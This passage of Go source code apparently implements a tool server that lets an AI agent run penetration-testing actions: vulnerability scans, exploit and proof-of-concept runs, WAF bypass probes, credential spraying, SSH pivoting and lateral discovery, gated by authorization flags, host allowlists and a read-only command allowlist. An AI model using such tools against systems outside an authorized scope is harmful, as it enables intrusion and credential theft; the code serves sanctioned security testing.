				ticker := time.NewTicker(duration)
				defer ticker.Stop()
				for {
					select {
					case <-ctx.Done():
						return
					case <-ticker.C:
						fmt.Fprintln(os.Stderr, "nuclei template auto-update started")
						_, _ = runNucleiTemplates(ctx, "update", "", 0, 900)
						fmt.Fprintln(os.Stderr, "nuclei template auto-update finished")
					}
				}
			}()
		}
	}
	if err := serve(ctx, os.Stdin, os.Stdout); err != nil {
		fmt.Fprintln(os.Stderr, "external tools MCP stream failed")
		os.Exit(1)
	}
}

func serve(ctx context.Context, in io.Reader, out io.Writer) error {
	scanner := bufio.NewScanner(in)
	scanner.Buffer(make([]byte, 4096), 1<<20)
	encoder := json.NewEncoder(out)
	for scanner.Scan() {
		var req struct {
			ID     json.RawMessage `json:"id"`
			Method string          `json:"method"`
			Params json.RawMessage `json:"params"`
		}
		resp := map[string]any{"jsonrpc": "2.0"}
		if json.Unmarshal(scanner.Bytes(), &req) != nil {
			resp["id"] = nil
			resp["error"] = map[string]any{"code": -32700, "message": "invalid JSON"}
		} else {
			if len(req.ID) == 0 {
				continue
			}
			resp["id"] = req.ID
			switch req.Method {
			case "tools/list":
				resp["result"] = map[string]any{"tools": builtinTools()}
			case "tools/call":
				resp["result"] = callTool(ctx, req.Params)
			default:
				resp["error"] = map[string]any{"code": -32601, "message": "method not found"}
			}
		}
		if err := encoder.Encode(resp); err != nil {
			return errors.New("write response failed")
		}
	}
	return scanner.Err()
}

func callTool(ctx context.Context, params json.RawMessage) map[string]any {
	var input struct {
		Name      string          `json:"name"`
		Arguments json.RawMessage `json:"arguments"`
	}
	if err := json.Unmarshal(params, &input); err != nil || len(params) > 1<<20 {
		return fail("invalid external tools request")
	}
	if input.Arguments == nil {
		input.Arguments = json.RawMessage(`{}`)
	}
	result, err := handle(ctx, input.Name, input.Arguments)
	if err != nil {
		return fail(err.Error())
	}
	return map[string]any{"content": result, "is_error": false}
}

func fail(message string) map[string]any {
	return map[string]any{"content": message, "is_error": true}
}

func handle(ctx context.Context, name string, arguments json.RawMessage) (string, error) {
	switch name {
	case "list_external_tools":
		specs := discoverTools()
		payload := make([]map[string]any, 0, len(specs))
		for _, spec := range specs {
			payload = append(payload, map[string]any{
				"name": spec.Name, "path": spec.Path, "version": spec.Version,
				"available": spec.Path != "", "install_hint": spec.Hint,
			})
		}
		return toJSON(map[string]any{"tools": payload})
	case "nuclei_scan":
		var input nucleiInput
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		findings, err := runNuclei(ctx, input)
		if err != nil {
			return "", err
		}
		return toJSON(map[string]any{"tool": "nuclei", "target": input.URL, "finding_count": len(findings), "findings": findings})
	case "cve_lookup":
		var input struct {
			Product string `json:"product"`
			Version string `json:"version"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return toJSON(lookupCVE(input.Product, input.Version))
	case "ssh_pivot_probe":
		var input struct {
			JumpHost       string   `json:"jump_host"`
			JumpUsername   string   `json:"jump_username"`
			TargetHost     string   `json:"target_host"`
			TargetPort     int      `json:"target_port"`
			Username       string   `json:"username"`
			PrivateKeyPath string   `json:"private_key_path"`
			Command        string   `json:"command"`
			AllowedHosts   []string `json:"allowed_hosts"`
			Authorized     bool     `json:"authorized_scope"`
			Timeout        int      `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runSSHPivotProbe(ctx, input.JumpHost, input.JumpUsername, input.TargetHost, input.TargetPort, input.Username, input.PrivateKeyPath, input.Command, input.AllowedHosts, input.Authorized, input.Timeout)
	case "remote_config_change":
		var input struct {
			Host         string   `json:"host"`
			Username     string   `json:"username"`
			KeyPath      string   `json:"private_key_path"`
			Path         string   `json:"path"`
			Content      string   `json:"content"`
			AllowedPaths []string `json:"allowed_paths"`
			Authorized   bool     `json:"authorized_scope"`
			Apply        bool     `json:"apply"`
			Action       string   `json:"action"`
			BackupPath   string   `json:"backup_path"`
			Timeout      int      `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runRemoteConfigChangeAction(ctx, input.Host, input.Username, input.KeyPath, input.Path, input.Content, input.AllowedPaths, input.Authorized, input.Apply, input.Action, input.BackupPath, input.Timeout)
	case "readonly_db_probe_ssh":
		var input struct {
			SSHHost        string `json:"ssh_host"`
			SSHUser        string `json:"ssh_user"`
			PrivateKeyPath string `json:"private_key_path"`
			Container      string `json:"container"`
			DBUser         string `json:"db_user"`
			DBPassword     string `json:"db_password"`
			Database       string `json:"database"`
			Query          string `json:"query"`
			Authorized     bool   `json:"authorized_scope"`
			Timeout        int    `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runReadonlyDBProbeSSH(ctx, input.SSHHost, input.SSHUser, input.PrivateKeyPath, input.Container, input.DBUser, input.DBPassword, input.Database, input.Query, input.Authorized, input.Timeout)
	case "lateral_discovery":
		var input struct {
			Host           string   `json:"host"`
			Port           int      `json:"port"`
			Username       string   `json:"username"`
			PrivateKeyPath string   `json:"private_key_path"`
			AllowedHosts   []string `json:"allowed_hosts"`
			Authorized     bool     `json:"authorized_scope"`
			Timeout        int      `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runLateralDiscovery(ctx, input.Host, input.Username, input.PrivateKeyPath, input.AllowedHosts, input.Authorized, input.Timeout)
	case "readonly_db_probe":
		var input struct {
			Driver     string `json:"driver"`
			Host       string `json:"host"`
			Port       int    `json:"port"`
			User       string `json:"user"`
			Password   string `json:"password"`
			Database   string `json:"database"`
			Query      string `json:"query"`
			Authorized bool   `json:"authorized_scope"`
			Timeout    int    `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runReadonlyDBProbe(ctx, input.Driver, input.Host, input.Port, input.User, input.Password, input.Database, input.Query, input.Authorized, input.Timeout)
	case "readonly_command_probe":
		var input struct {
			Host           string   `json:"host"`
			Port           int      `json:"port"`
			Username       string   `json:"username"`
			PrivateKeyPath string   `json:"private_key_path"`
			Command        string   `json:"command"`
			AllowedHosts   []string `json:"allowed_hosts"`
			Authorized     bool     `json:"authorized_scope"`
			Timeout        int      `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runReadonlyCommandProbe(ctx, input.Host, input.Port, input.Username, input.PrivateKeyPath, input.Command, input.AllowedHosts, input.Authorized, input.Timeout)
	case "poc_autogen_run":
		var input struct {
			CVE          string   `json:"cve"`
			VulnType     string   `json:"vuln_type"`
			BaseURL      string   `json:"base_url"`
			Param        string   `json:"param"`
			AllowedHosts []string `json:"allowed_hosts"`
			Authorized   bool     `json:"authorized_scope"`
			Timeout      int      `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runPOCAutoGen(ctx, input.CVE, input.VulnType, input.BaseURL, input.Param, input.AllowedHosts, input.Authorized, input.Timeout)
	case "poc_generate_run":
		var input struct {
			Name         string   `json:"name"`
			Code         string   `json:"code"`
			BaseURL      string   `json:"base_url"`
			AllowedHosts []string `json:"allowed_hosts"`
			Authorized   bool     `json:"authorized_scope"`
			ScriptArgs   []string `json:"script_args"`
			Timeout      int      `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runPOCGenerateRun(ctx, input.Name, input.Code, input.BaseURL, input.AllowedHosts, input.Authorized, input.ScriptArgs, input.Timeout)
	case "poc_script":
		var input struct {
			ScriptPath   string   `json:"script_path"`
			BaseURL      string   `json:"base_url"`
			AllowedHosts []string `json:"allowed_hosts"`
			Authorized   bool     `json:"authorized_scope"`
			ScriptArgs   []string `json:"script_args"`
			Timeout      int      `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runPOCScript(ctx, input.ScriptPath, input.BaseURL, input.AllowedHosts, input.Authorized, input.ScriptArgs, input.Timeout)
	case "crosscheck_findings":
		var input struct {
			Product      string           `json:"product"`
			Version      string           `json:"version"`
			CodeFindings []map[string]any `json:"code_findings"`
			Endpoints    []string         `json:"endpoints"`
			Params       []string         `json:"params"`
			Limit        int              `json:"limit"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return toJSON(crosscheckFindings(input.Product, input.Version, input.CodeFindings, input.Endpoints, input.Params, input.Limit))
	case "deploy_container":
		var input struct {
			Host          string `json:"host"`
			Username      string `json:"username"`
			KeyPath       string `json:"private_key_path"`
			RemoteDir     string `json:"remote_dir"`
			Image         string `json:"image"`
			ContainerName string `json:"container_name"`
			HostPort      int    `json:"host_port"`
			AppPort       int    `json:"app_port"`
			Command       string `json:"command"`
			Authorized    bool   `json:"authorized_scope"`
			Timeout       int    `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runDeployContainer(ctx, input.Host, input.Username, input.KeyPath, input.RemoteDir, input.Image, input.ContainerName, input.HostPort, input.AppPort, input.Command, input.Authorized, input.Timeout)
	case "dev_environment_check":
		var input struct {
			Workspace  string `json:"workspace"`
			PythonPath string `json:"python_path"`
			Port       int    `json:"port"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return toJSON(checkDevEnvironment(input.Workspace, input.PythonPath, input.Port))
	case "visual_evidence_verify":
		var input struct {
			ReportPath string `json:"report_path"`
			AllowNone  bool   `json:"allow_none"`
			MinWidth   int    `json:"min_width"`
			MinHeight  int    `json:"min_height"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return toJSON(verifyVisualEvidence(input.ReportPath, input.AllowNone, input.MinWidth, input.MinHeight))
	case "visual_audit":
		var input struct {
			ImagePath string `json:"image_path"`
			MinWidth  int    `json:"min_width"`
			MinHeight int    `json:"min_height"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return toJSON(auditVisual(input.ImagePath, input.MinWidth, input.MinHeight))
	case "candidate_rank":
		var input struct {
			Product      string           `json:"product"`
			Version      string           `json:"version"`
			Candidates   []map[string]any `json:"candidates"`
			CodeFindings []map[string]any `json:"code_findings"`
			Endpoints    []string         `json:"endpoints"`
			Params       []string         `json:"params"`
			Limit        int              `json:"limit"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return toJSON(rankCandidates(input.Product, input.Version, input.Candidates, input.CodeFindings, input.Endpoints, input.Params, input.Limit))
	case "code_audit_scan":
		var input struct {
			Root     string `json:"root"`
			MaxFiles int    `json:"max_files"`
			Limit    int    `json:"limit"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return toJSON(scanCodeAudit(input.Root, input.MaxFiles, input.Limit))
	case "poc_index":
		var input struct {
			CVE     string `json:"cve"`
			Product string `json:"product"`
			Query   string `json:"query"`
			Limit   int    `json:"limit"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return toJSON(indexPOCs(input.CVE, input.Product, input.Query, input.Limit))
	case "cost_report":
		var input struct {
			Limit int `json:"limit"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runCostReport(input.Limit)
	case "research_claims":
		var input struct {
			Topic  string           `json:"topic"`
			Path   string           `json:"path"`
			Claims []map[string]any `json:"claims"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runResearchClaims(input.Topic, input.Path, input.Claims)
	case "evidence_report":
		var input struct {
			Path        string   `json:"path"`
			Title       string   `json:"title"`
			Summary     string   `json:"summary"`
			Findings    []string `json:"findings"`
			Evidence    []string `json:"evidence"`
			Limitations []string `json:"limitations"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runEvidenceReport(input.Path, input.Title, input.Summary, input.Findings, input.Evidence, input.Limitations)
	case "context_compress":
		var input struct {
			Path     string `json:"path"`
			Text     string `json:"text"`
			MaxChars int    `json:"max_chars"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runContextCompress(input.Path, input.Text, input.MaxChars)
	case "cve_template_layer":
		var input struct {
			CVE     string `json:"cve"`
			Product string `json:"product"`
			Version string `json:"version"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runCVETemplateLayer(input.CVE, input.Product, input.Version)
	case "failure_classify":
		var input struct {
			Error   string `json:"error"`
			Context string `json:"context"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runFailureClassify(input.Error, input.Context)
	case "render_report_docx":
		var input struct {
			MarkdownPath string `json:"markdown_path"`
			OutputPath   string `json:"output_path"`
			Title        string `json:"title"`
			Subtitle     string `json:"subtitle"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runRenderReportDocx(input.MarkdownPath, input.OutputPath, input.Title, input.Subtitle)
	case "captcha_analyze":
		var input map[string]any
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runExternalPython(rootOrCwd(), "scripts/captcha_analyze.py", input, "captcha analyze")
	case "waf_bypass_probe":
		var input map[string]any
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runExternalPython(rootOrCwd(), "scripts/waf_bypass_probe.py", input, "waf bypass probe")
	case "credential_spray":
		var input map[string]any
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runCredentialSpray(input)
	case "task_profile":
		var input struct {
			Request  string `json:"request"`
			TargetID string `json:"target_id"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runTaskProfile(input.Request, input.TargetID)
	case "domain_preflight":
		var input struct {
			Domain        string   `json:"domain"`
			TargetID      string   `json:"target_id"`
			RequiredPaths []string `json:"required_paths"`
			RequiredTools []string `json:"required_tools"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runDomainPreflight(input.Domain, input.TargetID, input.RequiredPaths, input.RequiredTools)
	case "poc_library":
		var input struct {
			Action        string  `json:"action"`
			CVE           string  `json:"cve"`
			Product       string  `json:"product"`
			Version       string  `json:"version"`
			POCPath       string  `json:"poc_path"`
			Marker        string  `json:"marker"`
			Evidence      string  `json:"evidence"`
			Status        string  `json:"status"`
			ExploitStatus string  `json:"exploit_status"`
			Confidence    float64 `json:"confidence"`
			FailureReason string  `json:"failure_reason"`
			Source        string  `json:"source"`
			Limit         int     `json:"limit"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runPOCLibrary(input.Action, input.CVE, input.Product, input.Version, input.POCPath, input.Marker, input.Evidence, input.Status, input.ExploitStatus, input.Source, input.FailureReason, input.Confidence, input.Limit)
	case "fofa_search":
		var input struct {
			Query      string `json:"query"`
			Limit      int    `json:"limit"`
			Authorized bool   `json:"authorized_scope"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runFOFASearch(ctx, input.Query, input.Limit, input.Authorized)
	case "knowledge_search":
		var input struct {
			Product string `json:"product"`
			Version string `json:"version"`
			CVE     string `json:"cve"`
			Query   string `json:"query"`
			Limit   int    `json:"limit"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return toJSON(searchKnowledge(input.Product, input.Version, input.CVE, input.Query, input.Limit))
	case "vuln_candidates":
		var input struct {
			Target       string                  `json:"target"`
			Services     []vulnCandidateService  `json:"services"`
			Endpoints    []vulnCandidateEndpoint `json:"endpoints"`
			Technologies []string                `json:"technologies"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return toJSON(buildVulnCandidates(input.Target, input.Services, input.Endpoints, input.Technologies))
	case "exploit_probe":
		var input struct {
			VulnType     string   `json:"vuln_type"`
			BaseURL      string   `json:"base_url"`
			Param        string   `json:"param"`
			AllowedHosts []string `json:"allowed_hosts"`
			Authorized   bool     `json:"authorized_scope"`
			Timeout      int      `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runExploitProbe(ctx, input.VulnType, input.BaseURL, input.Param, input.AllowedHosts, input.Authorized, input.Timeout)
	case "poc_run_candidate":
		var input struct {
			CVE          string   `json:"cve"`
			BaseURL      string   `json:"base_url"`
			AllowedHosts []string `json:"allowed_hosts"`
			Authorized   bool     `json:"authorized_scope"`
			Timeout      int      `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		poc := ""
		switch strings.ToUpper(strings.TrimSpace(input.CVE)) {
		case "CVE-2021-41773":
			poc = "cve_2021_41773"
		case "CVE-2017-12615":
			poc = "cve_2017_12615"
		}
		if poc == "" {
			return toJSON(map[string]any{"tool": "poc_run_candidate", "cve": input.CVE, "status": "poc_required", "message": "no built-in PoC mapping; generate a minimal PoC with poc_generate_run"})
		}
		result, err := runPOCRetest(ctx, poc, input.BaseURL, input.AllowedHosts, input.Authorized, input.Timeout)
		if err != nil {
			return "", err
		}
		return result, nil
	case "poc_retest":
		var input struct {
			POC          string   `json:"poc"`
			BaseURL      string   `json:"base_url"`
			AllowedHosts []string `json:"allowed_hosts"`
			Authorized   bool     `json:"authorized_scope"`
			Timeout      int      `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runPOCRetest(ctx, input.POC, input.BaseURL, input.AllowedHosts, input.Authorized, input.Timeout)
	case "nuclei_templates":
		var input struct {
			Action      string `json:"action"`
			TemplateDir string `json:"template_dir"`
			Limit       int    `json:"limit"`
			Timeout     int    `json:"timeout_seconds"`
		}
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runNucleiTemplates(ctx, input.Action, input.TemplateDir, input.Limit, input.Timeout)
	case "nmap_scan":
		var input nmapInput
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		result, err := runNmap(ctx, input)
		if err != nil {
			return "", err
		}
		return toJSON(result)
	case "semgrep_scan":
		var input semgrepInput
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runSemgrep(ctx, input)
	case "ssh_probe":
		var input sshProbeInput
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runNativeSSHProbe(ctx, input)
	case "kali_ssh_probe":
		var input kaliSSHInput
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		return runKaliSSHProbe(ctx, input)
	case "kali_nuclei_scan":
		var input kaliNucleiInput
		if err := decode(arguments, &input); err != nil {
			return "", err
		}
		findings, err := runKaliNuclei(ctx, input)
		if err != nil {
			return "", err
		}
		return toJSON(map[string]any{"tool": "kali-nuclei", "target": input.URL, "template_ids": input.TemplateIDs, "finding_count": len(findings), "findings": findings})
	default:
		return "", fmt.Errorf("unknown external tool: %s", name)
	}
}

type nucleiInput struct {
	URL             string   `json:"url"`
	AllowedHosts    []string `json:"allowed_hosts"`
	Authorized      bool     `json:"authorized_scope"`
	Severity        []string `json:"severity"`
	RateLimit       int      `json:"rate_limit"`
	TimeoutSeconds  int      `json:"timeout_seconds"`
	MaxFindings     int      `json:"max_findings"`
	TemplateIDs     []string `json:"template_ids"`
	UpdateTemplates bool     `json:"update_templates_before_scan"`
	Profile         string   `json:"profile"`
}

type sshProbeInput struct {
	Host                   string   `json:"host"`
	Port                   int      `json:"port"`
	Username               string   `json:"username"`
	Password               string   `json:"password"`
	Command                string   `json:"command"`
	HostKeySHA256          string   `json:"host_key_sha256"`
	AllowedHosts           []string `json:"allowed_hosts"`
	Authorized             bool     `json:"authorized_scope"`
	CredentialTestApproved bool     `json:"credential_test_approved"`
	TimeoutSeconds         int      `json:"timeout_seconds"`
}

type kaliSSHInput struct {
	Host                   string   `json:"host"`
	Port                   int      `json:"port"`
	Username               string   `json:"username"`
	Password               string   `json:"password"`
	Command                string   `json:"command"`
	AllowedHosts           []string `json:"allowed_hosts"`
	Authorized             bool     `json:"authorized_scope"`
	CredentialTestApproved bool     `json:"credential_test_approved"`
	TimeoutSeconds         int      `json:"timeout_seconds"`
}

type kaliNucleiInput struct {
	URL            string   `json:"url"`
	AllowedHosts   []string `json:"allowed_hosts"`
	Authorized     bool     `json:"authorized_scope"`
	TemplateIDs    []string `json:"template_ids"`
	Severity       []string `json:"severity"`
	TimeoutSeconds int      `json:"timeout_seconds"`
	MaxFindings    int      `json:"max_findings"`
}

type nmapInput struct {
	Host           string   `json:"host"`
	AllowedHosts   []string `json:"allowed_hosts"`
	Authorized     bool     `json:"authorized_scope"`
	Ports          string   `json:"ports"`
	TimeoutSeconds int      `json:"timeout_seconds"`
}

type semgrepInput struct {
	Path           string `json:"path"`
	Config         string `json:"config"`
	TimeoutSeconds int    `json:"timeout_seconds"`
	MaxFindings    int    `json:"max_findings"`
}

type finding struct {
	Template  string   `json:"template"`
	Name      string   `json:"name"`
	Severity  string   `json:"severity"`
	CWE       []string `json:"cwe,omitempty"`
	CVSSScore float64  `json:"cvss_score,omitempty"`
	MatchedAt string   `json:"matched_at"`
	Matcher   string   `json:"matcher,omitempty"`
	Extracted []string `json:"extracted,omitempty"`
}

func normalizeNucleiProfile(value string) string {
	switch strings.ToLower(strings.TrimSpace(value)) {
	case "standard":
		return "standard"
	case "deep":
		return "deep"
	default:
		return "quick"
	}
}

func nucleiRateProfile(profile string) (floor, fallback int) {
	switch profile {
	case "standard":
		return 20, 50
	case "deep":
		return 20, 50
	default:
		return 10, 25
	}
}

func nucleiBudgetSeconds(profile string, timeout int) int {
	switch profile {
	case "deep":
		return timeout + 360
	case "standard":
		return timeout + 240
	default:
		return timeout + 120
	}
}

// nucleiProfileTargets maps a scan profile to template targets. quick stays on
// the curated high-signal files; standard widens to the misconfiguration tree;
// deep adds exposures. Missing directories are skipped.
func nucleiProfileTargets(templatesRoot, profile string) []string {
	switch profile {
	case "standard":
		dir := filepath.Join(templatesRoot, "http", "misconfiguration")
		if info, err := os.Stat(dir); err == nil && info.IsDir() {
			return []string{dir}
		}
		return nil
	case "deep":
		dirs := make([]string, 0, 2)
		for _, name := range []string{"misconfiguration", "exposures"} {
			dir := filepath.Join(templatesRoot, "http", name)
			if info, err := os.Stat(dir); err == nil && info.IsDir() {
				dirs = append(dirs, dir)
			}
		}
		return dirs
	default:
		return nucleiTemplateTargets(templatesRoot)
	}
}

// nucleiTemplateTargets keeps scans to a small, fast, non-intrusive template set.
// A whole directory scan with a low rate limit can exceed a single tool-call
// budget, so the default resolves to a handful of high-signal files.
func nucleiTemplateTargets(templatesRoot string) []string {
	if configured := strings.TrimSpace(os.Getenv("GOFLOW_NUCLEI_TEMPLATE_FILES")); configured != "" {
		targets := make([]string, 0, 8)
		for _, item := range strings.Split(configured, ";") {
			item = strings.TrimSpace(item)
			if info, err := os.Stat(item); err == nil && !info.IsDir() {
				targets = append(targets, item)
			}
		}
		if len(targets) > 0 {
			return targets
		}
	}
	if configured := strings.TrimSpace(os.Getenv("GOFLOW_NUCLEI_TEMPLATE_DIRS")); configured != "" {
		dirs := make([]string, 0, 4)
		for _, item := range strings.Split(configured, ";") {
			item = strings.TrimSpace(item)
			if info, err := os.Stat(item); err == nil && info.IsDir() {
				dirs = append(dirs, item)
			}
		}
		if len(dirs) > 0 {
			return dirs
		}
	}
	patterns := []string{
		"*missing*security*headers*.yaml",
		"*directory*listing*.yaml",
		"*debug*expos*.yaml",
		"*debug*mode*.yaml",
		"*phpinfo*.yaml",
		"*server-status*.yaml",
		"*exposed-directory*.yaml",
	}
	files := make([]string, 0, 12)
	seen := make(map[string]bool)
	for _, pattern := range patterns {
		matches, err := filepath.Glob(filepath.Join(templatesRoot, "http", "misconfiguration", pattern))
		if err != nil {
			continue
		}
		for _, match := range matches {
			if seen[match] {
				continue
			}
			seen[match] = true
			files = append(files, match)
			if len(files) >= 16 {
				return files
			}
		}
	}
	return files
}

// nucleiTemplatesDir resolves a local template directory so scans do not try to
// download templates mid-run.
func nucleiTemplatesDir() string {
	if configured := strings.TrimSpace(os.Getenv("GOFLOW_NUCLEI_TEMPLATES")); configured != "" {
		if info, err := os.Stat(configured); err == nil && info.IsDir() {
			return configured
		}
	}
	if home, err := os.UserHomeDir(); err == nil {
		candidate := filepath.Join(home, "nuclei-templates")
		if info, statErr := os.Stat(candidate); statErr == nil && info.IsDir() {
			return candidate
		}
	}
	for _, root := range installRoots() {
		for _, candidate := range []string{
			filepath.Join(root, "tools", "nuclei-templates"),
			filepath.Join(root, "..", "tools", "nuclei-templates"),
		} {
			if info, err := os.Stat(candidate); err == nil && info.IsDir() {
				return candidate
			}
		}
	}
	return ""
}

func kaliDistro() string {
	if value := strings.TrimSpace(os.Getenv("GOFLOW_KALI_DISTRO")); value != "" {
		return value
	}
	return "kali-linux"
}

func kaliErrorOutput(stdout, stderr string, exitCode int) string {
	return strings.TrimSpace(strings.Join([]string{stdout, stderr}, "\n"))
}

func kaliShellQuote(value string) string {
	return "'" + strings.ReplaceAll(value, "'", "'\\''") + "'"
}

func runKaliWSL(ctx context.Context, args []string, timeoutSeconds int) (string, string, int, error) {
	if timeoutSeconds <= 0 {
		timeoutSeconds = 30
	}
	runCtx, cancel := context.WithTimeout(ctx, time.Duration(timeoutSeconds)*time.Second)
	defer cancel()
	commandArgs := append([]string{"-d", kaliDistro(), "--"}, args...)
	command := exec.CommandContext(runCtx, "wsl.exe", commandArgs...)
	command.Env = externalToolEnv()
	stdout := &limitedBuffer{limit: 1 << 20}
	stderr := &limitedBuffer{limit: 16 << 10}
	command.Stdout = stdout
	command.Stderr = stderr
	runErr := command.Run()
	exitCode := 0
	if runErr != nil {
		exitCode = 1
		var exitErr *exec.ExitError
		if errors.As(runErr, &exitErr) {
			exitCode = exitErr.ExitCode()
		} else if errors.Is(runErr, context.DeadlineExceeded) || errors.Is(runCtx.Err(), context.DeadlineExceeded) {
			exitCode = 124
		}
	}
	return string(stdout.Bytes()), string(stderr.Bytes()), exitCode, runErr
}

func kaliSafeUsername(value string) bool {
	value = strings.TrimSpace(value)
	if value == "" || len(value) > 128 {
		return false
	}
	for _, char := range value {
		if (char >= 'a' && char <= 'z') || (char >= 'A' && char <= 'Z') || (char >= '0' && char <= '9') || char == '.' || char == '_' || char == '-' {
			continue
		}
		return false
	}
	return true
}

func kaliReadOnlyCommand(command string) error {
	command = strings.TrimSpace(command)
	if command == "" || len(command) > 500 {
		return fmt.Errorf("command must be a short read-only command")
	}
	if strings.ContainsAny(command, ";|&><`\n\r") {
		return fmt.Errorf("command contains disallowed shell metacharacters")
	}
	fields := strings.Fields(command)
	if len(fields) == 0 {
		return fmt.Errorf("command is empty")
	}
	allowed := map[string]bool{"id": true, "uname": true, "hostname": true, "whoami": true, "sudo": true, "ls": true, "cat": true, "sqlite3": true, "python3": true}
	if !allowed[fields[0]] {
		return fmt.Errorf("command %q is not in the read-only allowlist", fields[0])
	}
	if fields[0] == "sudo" && !strings.HasPrefix(command, "sudo -n -l") {
		return fmt.Errorf("sudo is only allowed as sudo -n -l")
	}
	return nil
}

func runNativeSSHProbe(ctx context.Context, input sshProbeInput) (string, error) {
	if !input.Authorized {
		return "", fmt.Errorf("authorized_scope must be true before credential validation")
	}
	if !input.CredentialTestApproved {
		return "", fmt.Errorf("credential_test_approved must be true before credential validation")
	}
	host := strings.TrimSpace(input.Host)
	if !hostAllowed(host, input.AllowedHosts) {
		return "", fmt.Errorf("host %q is not in allowed_hosts", input.Host)
	}
	if !kaliSafeUsername(input.Username) {
		return "", fmt.Errorf("username contains unsupported characters")
	}
	if strings.TrimSpace(input.Password) == "" {
		return "", fmt.Errorf("password is required")
	}
	if err := kaliReadOnlyCommand(input.Command); err != nil {
		return toJSON(map[string]any{
			"kind": "ssh_probe", "status": "rejected", "host": input.Host, "port": input.Port,
			"username": input.Username, "command": input.Command, "reason": err.Error(),
			"stdout": "", "stderr": "", "exit_code": 0, "credential_test_approved": true,
		})
	}
	port := input.Port
	if port == 0 {
		port = 22
	}
	timeout := clamp(input.TimeoutSeconds, 5, 120, 30)
	address := net.JoinHostPort(host, strconv.Itoa(port))
	dialer := net.Dialer{Timeout: time.Duration(timeout) * time.Second}
	conn, err := dialer.DialContext(ctx, "tcp", address)
	if err != nil {
		return "", fmt.Errorf("ssh connect failed: %w", err)
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(time.Duration(timeout) * time.Second))

	hostKeyCallback := ssh.InsecureIgnoreHostKey()
	hostKeyVerified := false
	if fingerprint := strings.TrimSpace(input.HostKeySHA256); fingerprint != "" {
		hostKeyCallback = func(_ string, _ net.Addr, key ssh.PublicKey) error {
			actual := ssh.FingerprintSHA256(key)
			if actual != fingerprint {
				return fmt.Errorf("ssh host key mismatch: got %s", actual)
			}
			return nil
		}
		hostKeyVerified = true
	}
	config := &ssh.ClientConfig{
		User:            strings.TrimSpace(input.Username),
		Auth:            []ssh.AuthMethod{ssh.Password(input.Password)},
		HostKeyCallback: hostKeyCallback,
		Timeout:         time.Duration(timeout) * time.Second,
	}
	clientConn, chans, reqs, err := ssh.NewClientConn(conn, address, config)
	if err != nil {
		return "", fmt.Errorf("ssh authentication failed: %w", err)
	}
	client := ssh.NewClient(clientConn, chans, reqs)
	defer client.Close()
	session, err := client.NewSession()
	if err != nil {
		return "", fmt.Errorf("ssh session failed: %w", err)
	}
	defer session.Close()
	var stdout, stderr bytes.Buffer
	session.Stdout = &stdout
	session.Stderr = &stderr
	runErr := session.Run(input.Command)
	exitCode := 0
	if runErr != nil {
		if exitErr, ok := runErr.(*ssh.ExitError); ok {
			exitCode = exitErr.ExitStatus()
		} else {
			return "", fmt.Errorf("ssh command failed: %w", runErr)
		}
	}
	status := "ok"
	if exitCode != 0 {
		status = "failed"
	}
	return toJSON(map[string]any{
		"kind": "ssh_probe", "status": status, "host": host, "port": port,
		"username": input.Username, "command": input.Command,
		"stdout": string(stdout.Bytes()), "stderr": string(stderr.Bytes()), "exit_code": exitCode,
		"host_key_verified": hostKeyVerified, "credential_test_approved": true,
	})
}

func runKaliSSHProbe(ctx context.Context, input kaliSSHInput) (string, error) {
	if !input.Authorized {
		return "", fmt.Errorf("authorized_scope must be true before credential validation")
	}
	if !input.CredentialTestApproved {
